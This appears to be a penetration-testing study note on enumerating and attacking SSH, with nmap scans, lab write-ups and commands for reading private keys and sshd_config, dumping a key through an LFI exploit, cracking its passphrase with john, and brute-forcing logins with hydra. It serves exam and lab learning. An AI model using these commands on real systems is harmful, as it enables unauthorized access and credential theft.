# SSH — 22

## Goal

Banner, version, valid users, keys. A private key on disk is loot, not a detail.

## Enumeration

### Footprinting

```shell
nmap <ip> -p 22 -sV -sC                   # banner, host keys, auth methods
nmap <ip> -p 22 --script ssh*             # all ssh scripts (ls $(locate nmap/scripts) | grep ssh)
```

### Interact

```shell
ssh <user>@<ip>
ssh -i <key> <user>@<ip>                  # key-based login
ssh -o PreferredAuthentications=password <user>@<ip>
nc -nv <ip> 22                            # raw banner
```

### Local configuration (after foothold)

```shell
cat /etc/ssh/sshd_config | grep -v "#"    # PermitRootLogin, PasswordAuthentication, AllowUsers
cat ~/.ssh/authorized_keys                # keys allowed to log in
```

## Attacks

Full list with commands: [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/22 SSH/SSH Attacks|SSH Attacks]].

| # | Attack | Dedicated note |
|---|--------|----------------|
| 1 | Password brute force | — |
| 2 | Password reuse / spraying | [[OSCP/TTP/🧩 Pre-exploitation/Password Attacks/Index\|Password Attacks]] |
| 3 | Private key found → crack passphrase | — |
| 4 | Writable `authorized_keys` → login | — |
| 5 | Weak configuration | — |

## Dangerous Settings

```shell
PermitRootLogin yes          # root can log in directly
PasswordAuthentication yes   # passwords allowed (brute force possible)
PermitEmptyPasswords yes     # empty password accepted
AllowUsers <user>            # reveals valid usernames
```

## Common Vulnerabilities

```shell
# Old OpenSSH versions → searchsploit openssh <version>
# User enumeration on old versions (CVE-2018-15473)
```

## Next

| Finding | Go to |
| --- | --- |
| Valid users | [[OSCP/TTP/🧩 Pre-exploitation/Password Attacks/Index\|Password Attacks]] |
| Private key | crack passphrase, then `ssh -i` |
| Writable home | `authorized_keys` |

## Seen in

- **WEBSRV1** (Assembling the Pieces) — private key dumped through a web LFI, passphrase cracked with `john`, then login as `daniela`. [[OSCP/Assembling the Pieces/Beyond/WEBSRV1/22 SSH/Initial Foothold|Initial Foothold]]

  ```shell
  python3 50420.py http://<ip> /home/daniela/.ssh/id_rsa
  ssh2john id_rsa > ssh.hash
  john --wordlist=/usr/share/wordlists/rockyou.txt ssh.hash
  ssh -i id_rsa daniela@<ip>
  ```

- **E122** (Challenge Lab 1 - MedTech) — SSH password brute force with `hydra`, `offsec:password`. [[OSCP/Challange Labs/Challange 1 - MedTech/Information Gathering/External/192.168.X.122 E122/Initial Access|Initial Access]]

  ```shell
  hydra -l offsec -P /usr/share/wordlists/rockyou.txt ssh://<ip>
  ```

- **I14** (Challenge Lab 1 - MedTech) — private key found on E122, reused to log in as `mario`. [[OSCP/Challange Labs/Challange 1 - MedTech/Information Gathering/Internal/172.16.X.14 I14/Initial Access|Initial Access]]

  ```shell
  ssh -i id_rsa mario@<ip>
  ```

- **Nickel** (PG Windows) — `OpenSSH for_Windows_8.1`, login with credentials found on FTP. [[OSCP/Proving Grounds/Windows/Nickel/Initial Access|Initial Access]]

  ```shell
  ssh <user>@<ip>
  ```

- **InfoSec Prep** (PG) — private key in the web root, then `ssh -i`. [[OSCP/Proving Grounds/Untitled/InfoSec Prep|InfoSec Prep]]

  ```shell
  ssh -i secrets <user>@<ip>
  ```
